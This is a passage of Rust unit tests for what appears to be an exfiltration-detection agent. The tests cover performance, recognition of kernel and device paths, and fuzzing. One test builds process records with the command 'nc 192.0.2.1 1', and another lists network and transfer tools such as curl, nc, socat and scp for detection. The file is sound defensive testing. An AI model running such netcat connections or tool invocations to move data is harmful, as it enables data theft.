    fn many_pipes_take_no_longer_each() {
        let began = Instant::now();
        let mut e = Ends::new();
        for i in 0..30_000u64 {
            let mut x = p(5, 1, "/home/ann/nc", "nc 192.0.2.1 1");
            x.user = "ann".into();
            e.add(End::of(&x, Some(i), Some(i + 1)));
            if i % 1000 == 0 {
                e.joined(&|_, _| None);
            }
        }
        assert!(began.elapsed() < Duration::from_secs(5));
    }

    #[test]
    fn what_must_not_be_read() {
        for (file, kernel) in [
            ("/proc/kmsg", true),
            ("/dev/sda", true),
            ("/dev/shm/x.tgz", false),
            ("/devel/x", false),
            ("/home/ann/proc/x", false),
        ] {
            assert_eq!(of_the_kernel(Path::new(file)), kernel, "{}", file);
        }
    }

    /// Whatever stands there, it must not stop the agent.
    #[test]
    fn anything_can_be_read() {
        anything::texts(include_str!("sends.rs"), |r, t| {
            host(t);
            worth_sending(t);
            whole_disk(t);
            put(t.as_bytes());
            kind_of(t, t.as_bytes());
            let name = r.of(&[
                "curl", "wget", "nc", "socat", "openssl", "ssh", "scp", "rsync", "telnet", "tar",
                "busybox", "dig", "pwsh", "python3",
            ]);
            let p = anything::process(r, name, t);
            sends(&p);
            dropped(&p);
            packs(&p);
        });
    }
}
